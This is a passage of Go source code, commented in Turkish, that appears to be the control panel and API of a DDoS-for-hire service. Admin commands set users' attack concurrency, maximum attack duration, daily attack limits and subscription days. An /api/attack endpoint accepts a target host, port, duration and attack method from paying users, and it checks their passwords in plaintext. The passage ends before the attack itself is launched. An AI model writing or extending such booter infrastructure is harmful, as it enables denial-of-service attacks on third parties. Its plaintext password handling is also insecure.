		terminal.Write([]byte(fmt.Sprintf("'%s' kullanicisinin star degeri '%v' olarak guncellendi.\r\n", target, newVal)))
		// (terminal log susturuldu)
		writeLog(adminLogFile, fmt.Sprintf("SET_STAR admin=%s target=%s value=%v", adminUsername, target, newVal))
		return true

	case "set_spambypass":
		if !perm(func(r *Role) bool { return r.SetSpambypassPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		target, err := adminPrompt(terminal, "Kullanici adi:", currentPrompt)
		if err != nil || target == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if !canActOnTargetOrSelf(adminUsername, target) {
			terminal.Write([]byte("Kendinizden yuksek veya esit seviyedeki bir kullaniciya bu islemi uygulayamazsiniz.\r\n"))
			return true
		}
		valStr, err := adminPrompt(terminal, "Spam bypass (true/false):", currentPrompt)
		if err != nil {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		var newVal bool
		switch strings.ToLower(valStr) {
		case "true":
			newVal = true
		case "false":
			newVal = false
		default:
			terminal.Write([]byte("Gecersiz deger. 'true' veya 'false' girin.\r\n"))
			return true
		}
		usersMu.Lock()
		u, ok := userMap[target]
		if !ok {
			usersMu.Unlock()
			terminal.Write([]byte("Kullanici bulunamadi: " + target + "\r\n"))
			return true
		}
		u.SpamBypass = newVal
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
		terminal.Write([]byte(fmt.Sprintf("'%s' kullanicisinin spam_bypass degeri '%v' olarak guncellendi.\r\n", target, newVal)))
		// (terminal log susturuldu)
		writeLog(adminLogFile, fmt.Sprintf("SET_SPAMBYPASS admin=%s target=%s value=%v", adminUsername, target, newVal))
		return true

	case "set_concurrent":
		if !perm(func(r *Role) bool { return r.SetConcurrentPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		target, err := adminPrompt(terminal, "Kullanici adi:", currentPrompt)
		if err != nil || target == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if !canActOnTargetOrSelf(adminUsername, target) {
			terminal.Write([]byte("Kendinizden yuksek veya esit seviyedeki bir kullaniciya bu islemi uygulayamazsiniz.\r\n"))
			return true
		}
		valStr, err := adminPrompt(terminal, "Yeni concurrent degeri:", currentPrompt)
		if err != nil || valStr == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		newVal, convErr := strconv.Atoi(valStr)
		if convErr != nil || newVal < 0 {
			terminal.Write([]byte("Gecersiz sayi.\r\n"))
			return true
		}
		usersMu.Lock()
		u, ok := userMap[target]
		if !ok {
			usersMu.Unlock()
			terminal.Write([]byte("Kullanici bulunamadi: " + target + "\r\n"))
			return true
		}
		u.Concurrent = newVal
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
		terminal.Write([]byte(fmt.Sprintf("'%s' kullanicisinin concurrent degeri '%d' olarak guncellendi.\r\n", target, newVal)))
		// (terminal log susturuldu)
		writeLog(adminLogFile, fmt.Sprintf("SET_CONCURRENT admin=%s target=%s value=%d", adminUsername, target, newVal))
		return true

	case "set_cooldown":
		if !perm(func(r *Role) bool { return r.SetCooldownPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		target, err := adminPrompt(terminal, "Kullanici adi:", currentPrompt)
		if err != nil || target == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if !canActOnTargetOrSelf(adminUsername, target) {
			terminal.Write([]byte("Kendinizden yuksek veya esit seviyedeki bir kullaniciya bu islemi uygulayamazsiniz.\r\n"))
			return true
		}
		valStr, err := adminPrompt(terminal, "Yeni cooldown degeri (saniye):", currentPrompt)
		if err != nil || valStr == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		newVal, convErr := strconv.Atoi(valStr)
		if convErr != nil || newVal < 0 {
			terminal.Write([]byte("Gecersiz sayi.\r\n"))
			return true
		}
		usersMu.Lock()
		u, ok := userMap[target]
		if !ok {
			usersMu.Unlock()
			terminal.Write([]byte("Kullanici bulunamadi: " + target + "\r\n"))
			return true
		}
		u.Cooldown = newVal
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
		terminal.Write([]byte(fmt.Sprintf("'%s' kullanicisinin cooldown degeri '%d' saniye olarak guncellendi.\r\n", target, newVal)))
		// (terminal log susturuldu)
		writeLog(adminLogFile, fmt.Sprintf("SET_COOLDOWN admin=%s target=%s value=%d", adminUsername, target, newVal))
		return true

	case "set_nick":
		if !perm(func(r *Role) bool { return r.SetNickPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		target, err := adminPrompt(terminal, "Mevcut kullanici adi:", currentPrompt)
		if err != nil || target == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if !canActOnTargetOrSelf(adminUsername, target) {
			terminal.Write([]byte("Kendinizden yuksek veya esit seviyedeki bir kullaniciya bu islemi uygulayamazsiniz.\r\n"))
			return true
		}
		newNick, err := adminPrompt(terminal, "Yeni kullanici adi:", currentPrompt)
		if err != nil || newNick == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if strings.ContainsAny(newNick, " \t\r\n") {
			terminal.Write([]byte("Kullanici adi bosluk veya tab karakteri iceremez.\r\n"))
			return true
		}
		usersMu.Lock()
		u, ok := userMap[target]
		if !ok {
			usersMu.Unlock()
			terminal.Write([]byte("Kullanici bulunamadi: " + target + "\r\n"))
			return true
		}
		if _, exists := userMap[newNick]; exists {
			usersMu.Unlock()
			terminal.Write([]byte("Bu kullanici adi zaten kullaniliyor: " + newNick + "\r\n"))
			return true
		}
		userCopy := *u
		userCopy.Username = newNick
		delete(userMap, target)
		userMap[newNick] = &userCopy
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
		// Eski kullanici adina ait aktif oturumlari kapat; yeni adla giris yapsinlar.
		kickUser(target)
		terminal.Write([]byte(fmt.Sprintf("Kullanici adi '%s' -> '%s' olarak degistirildi.\r\n", target, newNick)))
		// (terminal log susturuldu)
		writeLog(adminLogFile, fmt.Sprintf("SET_NICK admin=%s old=%s new=%s", adminUsername, target, newNick))
		return true

	case "set_password":
		if !perm(func(r *Role) bool { return r.SetPasswordPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		target, err := adminPrompt(terminal, "Kullanici adi:", currentPrompt)
		if err != nil || target == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if !canActOnTargetOrSelf(adminUsername, target) {
			terminal.Write([]byte("Kendinizden yuksek veya esit seviyedeki bir kullaniciya bu islemi uygulayamazsiniz.\r\n"))
			return true
		}
		newPass, err := adminPrompt(terminal, "Yeni sifre:", currentPrompt)
		if err != nil || newPass == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if strings.ContainsAny(newPass, " \t\r\n") {
			terminal.Write([]byte("Sifre bosluk veya tab karakteri iceremez.\r\n"))
			return true
		}
		usersMu.Lock()
		u, ok := userMap[target]
		if !ok {
			usersMu.Unlock()
			terminal.Write([]byte("Kullanici bulunamadi: " + target + "\r\n"))
			return true
		}
		u.Password = newPass
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
		// Kullaniciyi aktif oturumdan at, yeni sifre ile giris yapsin
		kicked := kickUser(target)
		msg := fmt.Sprintf("'%s' kullanicisinin sifresi guncellendi.", target)
		if kicked > 0 {
			msg += fmt.Sprintf(" (%d aktif oturum kapatildi)", kicked)
		}
		terminal.Write([]byte(msg + "\r\n"))
		// (terminal log susturuldu)
		writeLog(adminLogFile, fmt.Sprintf("SET_PASSWORD admin=%s target=%s", adminUsername, target))
		return true

	case "set_day":
		if !perm(func(r *Role) bool { return r.SetDayPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		target, err := adminPrompt(terminal, "Kullanici adi:", currentPrompt)
		if err != nil || target == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if !canActOnTargetOrSelf(adminUsername, target) {
			terminal.Write([]byte("Kendinizden yuksek veya esit seviyedeki bir kullaniciya bu islemi uygulayamazsiniz.\r\n"))
			return true
		}
		valStr, err := adminPrompt(terminal, "Abonelik suresi (gun):", currentPrompt)
		if err != nil || valStr == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		days, convErr := strconv.Atoi(valStr)
		if convErr != nil || days < 0 {
			terminal.Write([]byte("Gecersiz sayi.\r\n"))
			return true
		}
		newExpiry := time.Now().AddDate(0, 0, days).Format("2006-01-02")
		usersMu.Lock()
		u, ok := userMap[target]
		if !ok {
			usersMu.Unlock()
			terminal.Write([]byte("Kullanici bulunamadi: " + target + "\r\n"))
			return true
		}
		u.ExpiryDate = newExpiry
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
		terminal.Write([]byte(fmt.Sprintf("'%s' kullanicisinin abonelik suresi %d gun olarak ayarlandi. Bitis: %s\r\n", target, days, newExpiry)))
		// (terminal log susturuldu)
		writeLog(adminLogFile, fmt.Sprintf("SET_DAY admin=%s target=%s days=%d expiry=%s", adminUsername, target, days, newExpiry))
		return true

	case "set_time":
		if !perm(func(r *Role) bool { return r.SetTimePerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		target, err := adminPrompt(terminal, "Kullanici adi:", currentPrompt)
		if err != nil || target == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if !canActOnTargetOrSelf(adminUsername, target) {
			terminal.Write([]byte("Kendinizden yuksek veya esit seviyedeki bir kullaniciya bu islemi uygulayamazsiniz.\r\n"))
			return true
		}
		valStr, err := adminPrompt(terminal, "Maksimum saldiri suresi (saniye):", currentPrompt)
		if err != nil || valStr == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		newVal, convErr := strconv.Atoi(valStr)
		if convErr != nil || newVal < 0 {
			terminal.Write([]byte("Gecersiz sayi.\r\n"))
			return true
		}
		usersMu.Lock()
		u, ok := userMap[target]
		if !ok {
			usersMu.Unlock()
			terminal.Write([]byte("Kullanici bulunamadi: " + target + "\r\n"))
			return true
		}
		u.MaxTime = newVal
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
		terminal.Write([]byte(fmt.Sprintf("'%s' kullanicisinin max_time degeri '%d' saniye olarak guncellendi.\r\n", target, newVal)))
		// (terminal log susturuldu)
		writeLog(adminLogFile, fmt.Sprintf("SET_TIME admin=%s target=%s value=%d", adminUsername, target, newVal))
		return true

	case "set_daily_attack":
		if !perm(func(r *Role) bool { return r.SetDailyAttackPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		target, err := adminPrompt(terminal, "Kullanici adi:", currentPrompt)
		if err != nil || target == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if !canActOnTargetOrSelf(adminUsername, target) {
			terminal.Write([]byte("Kendinizden yuksek veya esit seviyedeki bir kullaniciya bu islemi uygulayamazsiniz.\r\n"))
			return true
		}
		valStr, err := adminPrompt(terminal, "Gunluk saldiri limiti (0 = sinirsiz):", currentPrompt)
		if err != nil || valStr == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		newVal, convErr := strconv.Atoi(valStr)
		if convErr != nil || newVal < 0 {
			terminal.Write([]byte("Gecersiz sayi.\r\n"))
			return true
		}
		usersMu.Lock()
		u, ok := userMap[target]
		if !ok {
			usersMu.Unlock()
			terminal.Write([]byte("Kullanici bulunamadi: " + target + "\r\n"))
			return true
		}
		u.DailyAttackLimit = newVal
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
		limitStr := fmt.Sprintf("%d", newVal)
		if newVal == 0 {
			limitStr = "sinirsiz"
		}
		terminal.Write([]byte(fmt.Sprintf("'%s' kullanicisinin gunluk saldiri limiti '%s' olarak guncellendi.\r\n", target, limitStr)))
		writeLog(adminLogFile, fmt.Sprintf("SET_DAILY_ATTACK admin=%s target=%s value=%d", adminUsername, target, newVal))
		return true

	case "disable_attacks":
		if !perm(func(r *Role) bool { return r.DisableAttacksPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		valStr, err := adminPrompt(terminal, "Saldirilari engelle? (true/false):", currentPrompt)
		if err != nil || valStr == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		valStr = strings.ToLower(strings.TrimSpace(valStr))
		if valStr != "true" && valStr != "false" {
			terminal.Write([]byte("Gecersiz deger. Sadece 'true' veya 'false' giriniz.\r\n"))
			return true
		}
		newDisabled := valStr == "true"
		setAttacksDisabled(newDisabled)
		if newDisabled {
			terminal.Write([]byte("[!] Tum saldirilар DURDURULDU. Artik hicbir kullanici/API saldiri gonderemez.\r\n"))
			writeLog(adminLogFile, fmt.Sprintf("DISABLE_ATTACKS admin=%s value=true", adminUsername))
		} else {
			terminal.Write([]byte("[+] Saldirilara izin verildi. Sistem normal calismasina devam ediyor.\r\n"))
			writeLog(adminLogFile, fmt.Sprintf("DISABLE_ATTACKS admin=%s value=false", adminUsername))
		}
		return true

	case "add_day":
		if !perm(func(r *Role) bool { return r.AddDayPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		target, err := adminPrompt(terminal, "Kullanici adi:", currentPrompt)
		if err != nil || target == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if !canActOnTargetOrSelf(adminUsername, target) {
			terminal.Write([]byte("Kendinizden yuksek veya esit seviyedeki bir kullaniciya bu islemi uygulayamazsiniz.\r\n"))
			return true
		}
		valStr, err := adminPrompt(terminal, "Eklenecek gun sayisi:", currentPrompt)
		if err != nil || valStr == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		days, convErr := strconv.Atoi(valStr)
		if convErr != nil || days < 0 {
			terminal.Write([]byte("Gecersiz sayi.\r\n"))
			return true
		}
		usersMu.Lock()
		u, ok := userMap[target]
		if !ok {
			usersMu.Unlock()
			terminal.Write([]byte("Kullanici bulunamadi: " + target + "\r\n"))
			return true
		}
		var base time.Time
		if u.ExpiryDate != "" {
			base, _ = time.ParseInLocation("2006-01-02", u.ExpiryDate, time.Local)
		}
		if base.IsZero() || base.Before(time.Now()) {
			base = time.Now()
		}
		newExpiry := base.AddDate(0, 0, days).Format("2006-01-02")
		u.ExpiryDate = newExpiry
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
		terminal.Write([]byte(fmt.Sprintf("'%s' kullanicisina %d gun eklendi. Yeni bitis: %s\r\n", target, days, newExpiry)))
		// (terminal log susturuldu)
		writeLog(adminLogFile, fmt.Sprintf("ADD_DAY admin=%s target=%s days=%d new_expiry=%s", adminUsername, target, days, newExpiry))
		return true

	case "add_day_all":
		if !perm(func(r *Role) bool { return r.AddDayAllPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		valStr, err := adminPrompt(terminal, "Herkese eklenecek gun sayisi:", currentPrompt)
		if err != nil || valStr == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		days, convErr := strconv.Atoi(valStr)
		if convErr != nil || days < 0 {
			terminal.Write([]byte("Gecersiz sayi.\r\n"))
			return true
		}

		// 1. Adim: Kilit altinda yalnizca kullanici adlarini topla.
		// Pointer saklamak yasak — kilit birakildiktan sonra pointer dangling olabilir.
		usersMu.RLock()
		var candidateNames []string
		for uname := range userMap {
			if uname == adminUsername {
				continue
			}
			candidateNames = append(candidateNames, uname)
		}
		usersMu.RUnlock()

		// 2. Adim: Rol seviyesi kontrolunu kilit disinda yap.
		// canActOnTarget kendi icinde gerekli kilitleri aliyor.
		// add_day_all toplu islem oldugundan adminUsername zaten 1. adimda atlanir;
		// kendi hesabina gun eklemek icin tekil add_day komutu kullanilmalidir.
		var allowedNames []string
		for _, uname := range candidateNames {
			if canActOnTarget(adminUsername, uname) {
				allowedNames = append(allowedNames, uname)
			}
		}

		// 3. Adim: Yazma kilidi altinda guncelleme yap.
		// userMap'ten pointer'i burada ve bu kilit icinde al — guvenli.
		usersMu.Lock()
		count := 0
		for _, uname := range allowedNames {
			u, ok := userMap[uname]
			if !ok {
				continue // kilit disinda baska goroutine silmis olabilir
			}
			var base time.Time
			if u.ExpiryDate != "" {
				base, _ = time.ParseInLocation("2006-01-02", u.ExpiryDate, time.Local)
			}
			if base.IsZero() || base.Before(time.Now()) {
				base = time.Now()
			}
			u.ExpiryDate = base.AddDate(0, 0, days).Format("2006-01-02")
			count++
		}
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
		terminal.Write([]byte(fmt.Sprintf("%d kullaniciya %d gun eklendi.\r\n", count, days)))
		// (terminal log susturuldu)
		writeLog(adminLogFile, fmt.Sprintf("ADD_DAY_ALL admin=%s days=%d affected=%d", adminUsername, days, count))
		return true

	case "delete_account":
		if !perm(func(r *Role) bool { return r.DeleteAccountPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		target, err := adminPrompt(terminal, "Silinecek kullanici adi:", currentPrompt)
		if err != nil || target == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if target == adminUsername {
			terminal.Write([]byte("Kendi hesabinizi silemezsiniz.\r\n"))
			return true
		}
		if !canActOnTarget(adminUsername, target) {
			terminal.Write([]byte("Kendinizden yuksek veya esit seviyedeki bir kullaniciya bu islemi uygulayamazsiniz.\r\n"))
			return true
		}
		confirm, err := adminPrompt(terminal, fmt.Sprintf("'%s' hesabini silmek istediginizden emin misiniz? (evet/hayir):", target), currentPrompt)
		if err != nil {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if strings.ToLower(confirm) != "evet" {
			terminal.Write([]byte("Islem iptal edildi.\r\n"))
			return true
		}
		kickUser(target)
		usersMu.Lock()
		if _, ok := userMap[target]; !ok {
			usersMu.Unlock()
			terminal.Write([]byte("Kullanici bulunamadi: " + target + "\r\n"))
			return true
		}
		delete(userMap, target)
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
		terminal.Write([]byte("Hesap silindi: " + target + "\r\n"))
		// (terminal log susturuldu)
		writeLog(adminLogFile, fmt.Sprintf("DELETE_ACCOUNT admin=%s target=%s", adminUsername, target))
		return true

	case "create_account":
		if !perm(func(r *Role) bool { return r.CreateAccountPerm }) {
			{ globalTemplatesMu.RLock(); _npTmpl := globalNoPermissionTemplate; globalTemplatesMu.RUnlock(); _npMsg := strings.TrimRight(_npTmpl, "\r\n"); terminal.Write([]byte(_npMsg + "\r\n")) }
			return true
		}
		newUsername, err := adminPrompt(terminal, "Yeni kullanici adi:", currentPrompt)
		if err != nil || newUsername == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if strings.ContainsAny(newUsername, " \t\r\n") {
			terminal.Write([]byte("Kullanici adi bosluk veya tab karakteri iceremez.\r\n"))
			return true
		}
		newPassword, err := adminPrompt(terminal, "Sifre:", currentPrompt)
		if err != nil || newPassword == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if strings.ContainsAny(newPassword, " \t\r\n") {
			terminal.Write([]byte("Sifre bosluk veya tab karakteri iceremez.\r\n"))
			return true
		}
		daysStr, err := adminPrompt(terminal, "Abonelik suresi (gun):", currentPrompt)
		if err != nil || daysStr == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		daysInt, convErr := strconv.Atoi(daysStr)
		if convErr != nil || daysInt < 0 {
			terminal.Write([]byte("Gecersiz sayi.\r\n"))
			return true
		}
		// Rol atama: atayan kisinin seviyesinden dusuk roller atanabilir.
		adminRole := getRoleOf(adminUsername)
		availableRoles := getAvailableRoleNames()
		var assignableRoles []string
		rolesMu.RLock()
		for _, rname := range availableRoles {
			if r, ok := roleMap[strings.ToLower(rname)]; ok {
				if adminRole != nil && adminRole.PermissionLvl > r.PermissionLvl {
					assignableRoles = append(assignableRoles, rname)
				}
			}
		}
		rolesMu.RUnlock()
		if len(assignableRoles) == 0 {
			assignableRoles = []string{"premium"}
		}
		newRole, err := adminPrompt(terminal, fmt.Sprintf("Rol (%s):", strings.Join(assignableRoles, "/")), currentPrompt)
		if err != nil || newRole == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		if !canSetRoleOnTarget(adminUsername, newRole) {
			terminal.Write([]byte("Bu rolu atamak icin yetki seviyeniz yetersiz.\r\n"))
			return true
		}
		concStr, err := adminPrompt(terminal, "Concurrent (es zamanli saldiri limiti):", currentPrompt)
		if err != nil || concStr == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		concInt, convErr := strconv.Atoi(concStr)
		if convErr != nil || concInt < 0 {
			terminal.Write([]byte("Gecersiz sayi.\r\n"))
			return true
		}
		spamStr, err := adminPrompt(terminal, "Spam bypass (true/false):", currentPrompt)
		if err != nil {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		var spamVal bool
		switch strings.ToLower(spamStr) {
		case "true":
			spamVal = true
		case "false":
			spamVal = false
		default:
			terminal.Write([]byte("Gecersiz deger. 'true' veya 'false' girin.\r\n"))
			return true
		}
		maxTimeStr, err := adminPrompt(terminal, "Maksimum saldiri suresi (saniye):", currentPrompt)
		if err != nil || maxTimeStr == "" {
			terminal.Write([]byte("Gecersiz giris.\r\n"))
			return true
		}
		maxTimeInt, convErr := strconv.Atoi(maxTimeStr)
		if convErr != nil || maxTimeInt < 0 {
			terminal.Write([]byte("Gecersiz sayi.\r\n"))
			return true
		}
		// set_vip_perm yoksa vip/star atayamaz
		var vipVal, starVal bool
		if hasPerm(adminUsername, func(r *Role) bool { return r.SetVipPerm }) {
			vipStr, err := adminPrompt(terminal, "VIP erisimi (true/false):", currentPrompt)
			if err != nil {
				terminal.Write([]byte("Gecersiz giris.\r\n"))
				return true
			}
			vipVal = strings.ToLower(vipStr) == "true"
		}
		if hasPerm(adminUsername, func(r *Role) bool { return r.SetStarPerm }) {
			starStr, err := adminPrompt(terminal, "Star erisimi (true/false):", currentPrompt)
			if err != nil {
				terminal.Write([]byte("Gecersiz giris.\r\n"))
				return true
			}
			starVal = strings.ToLower(starStr) == "true"
		}
		// set_daily_attack_perm yoksa gunluk limit sorulamaz; 0 (sinirsiz) atanir.
		var dailyLimitInt int
		if hasPerm(adminUsername, func(r *Role) bool { return r.SetDailyAttackPerm }) {
			dailyStr, err := adminPrompt(terminal, "Gunluk saldiri limiti (0 = sinirsiz):", currentPrompt)
			if err != nil || dailyStr == "" {
				terminal.Write([]byte("Gecersiz giris.\r\n"))
				return true
			}
			dailyLimitInt, convErr = strconv.Atoi(dailyStr)
			if convErr != nil || dailyLimitInt < 0 {
				terminal.Write([]byte("Gecersiz sayi.\r\n"))
				return true
			}
		}
		expiryDate := time.Now().AddDate(0, 0, daysInt).Format("2006-01-02")
		creationTime := time.Now().Format("2006-01-02 15:04:05")
		newUser := &User{
			Username:         newUsername,
			Password:         newPassword,
			Role:             strings.ToLower(newRole),
			Vip:              vipVal,
			Star:             starVal,
			ExpiryDate:       expiryDate,
			CreationTime:     creationTime,
			Concurrent:       concInt,
			SpamBypass:       spamVal,
			MaxTime:          maxTimeInt,
			DailyAttackLimit: dailyLimitInt,
			Theme:            "default",
			TotalAttacks:     0,
			LastAttack:       "",
			Ban:              false,
		}
		// TOCTOU fix: kullanici varligini yazma kilidi altinda son kez kontrol et.
		// Girdi toplama suresi boyunca baska bir goroutine ayni kullanici adini
		// olusturmamis olmalidir.
		usersMu.Lock()
		if _, exists := userMap[newUsername]; exists {
			usersMu.Unlock()
			terminal.Write([]byte("Bu kullanici adi zaten mevcut (eszamanli olusturma): " + newUsername + "\r\n"))
			return true
		}
		userMap[newUsername] = newUser
		usersMu.Unlock()
		scheduleSaveUsersToDisk()
		terminal.Write([]byte(fmt.Sprintf("Hesap olusturuldu: %s | Rol: %s | VIP: %v | Star: %v | Bitis: %s | Gunluk Limit: %d\r\n", newUsername, newRole, vipVal, starVal, expiryDate, dailyLimitInt)))
		writeLog(adminLogFile, fmt.Sprintf("CREATE_ACCOUNT admin=%s new_user=%s role=%s vip=%v star=%v expiry=%s daily_limit=%d", adminUsername, newUsername, newRole, vipVal, starVal, expiryDate, dailyLimitInt))
		return true

	}

	return false
}

// startAPIServer, HTTP REST API sunucusunu baslatir.
// Endpoint: GET /api/attack?username=<u>&password=<p>&host=<h>&port=<port>&time=<t>&method=<m>
// Basarili saldirilarda JSON response doner; hata durumunda hata mesaji iceren JSON doner.
func startAPIServer(port int) {
	mux := http.NewServeMux()
	mux.HandleFunc("/api/attack", handleAPIAttack)

	addr := fmt.Sprintf(":%d", port)
	fmt.Printf("API HTTP sunucusu %s portunda calisiyor.\n", addr)
	srv := &http.Server{
		Addr:         addr,
		Handler:      mux,
		ReadTimeout:  15 * time.Second,
		WriteTimeout: 15 * time.Second,
	}
	if err := srv.ListenAndServe(); err != nil {
		writeError(fmt.Sprintf("API sunucusu kapandi: %v", err))
	}
}

// apiError, JSON formatinda hata mesaji yazarak HTTP status kodu ile yanit doner.
func apiError(w http.ResponseWriter, code int, msg string) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(code)
	resp := map[string]interface{}{
		"success": false,
		"error":   msg,
	}
	_ = json.NewEncoder(w).Encode(resp)
}

// handleAPIAttack, /api/attack endpoint'ini isler.
func handleAPIAttack(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")

	// Sadece GET kabul et
	if r.Method != http.MethodGet {
		apiError(w, http.StatusMethodNotAllowed, "Sadece GET methodu kabul edilir.")
		return
	}

	q := r.URL.Query()
	username := strings.TrimSpace(q.Get("username"))
	password := strings.TrimSpace(q.Get("password"))
	host     := strings.TrimSpace(q.Get("host"))
	portStr  := strings.TrimSpace(q.Get("port"))
	timeStr  := strings.TrimSpace(q.Get("time"))
	methodName := strings.ToUpper(strings.TrimSpace(q.Get("method")))

	// Parametre eksiklik kontrolu
	if username == "" || password == "" || host == "" || portStr == "" || timeStr == "" || methodName == "" {
		apiError(w, http.StatusBadRequest, "Eksik parametre: username, password, host, port, time, method zorunludur.")
		return
	}

	// Kullanici dogrulama
	usersMu.RLock()
	u, ok := userMap[username]
	usersMu.RUnlock()

	if !ok || u.Password != password {
		apiError(w, http.StatusUnauthorized, "Kullanici adi veya sifre yanlis.")
		return
	}

	// Ban kontrolu
	if u.Ban {
		apiError(w, http.StatusForbidden, "Hesabiniz yasaklanmistir.")
		return
	}

	// Suré dolmus mu?
	if u.ExpiryDate != "" {
		expiryTime, parseErr := time.ParseInLocation("2006-01-02", u.ExpiryDate, time.Local)
		if parseErr == nil && time.Now().After(expiryTime.AddDate(0, 0, 1).Add(-time.Millisecond)) {
			apiError(w, http.StatusForbidden, "Hesabinizin suresi dolmustur.")
			return
		}
	}

	// API erisim kontrolu
	if !u.ApiAccess {
		apiError(w, http.StatusForbidden, "API erisim izniniz bulunmamaktadir. api_access: false")
		return
	}

	// Method kontrolu
	methodsMu.RLock()
	method, methodExists := methods[methodName]
	methodsMu.RUnlock()

	if !methodExists {
		apiError(w, http.StatusBadRequest, fmt.Sprintf("Gecersiz method: %s", methodName))
		return
	}

	// Method erisim yetkisi (vip/star/user/role)
	usersMu.RLock()
	userVip  := u.Vip
	userStar := u.Star
	userRole := u.Role
	usersMu.RUnlock()

	allowed := false
	if userRole == "owner" || userRole == "admin" {
		allowed = true
	} else if userVip && method.Vip {
		allowed = true
	} else if userStar && method.Star {
		allowed = true
	} else {
		allowed = method.User
	}
	if !allowed {
		apiError(w, http.StatusForbidden, "Bu method icin yetkiniz yok.")
		return
	}

	// Port parse
	portInt, portErr := strconv.Atoi(portStr)
	if portErr != nil || portInt < 0 || portInt > 65535 {
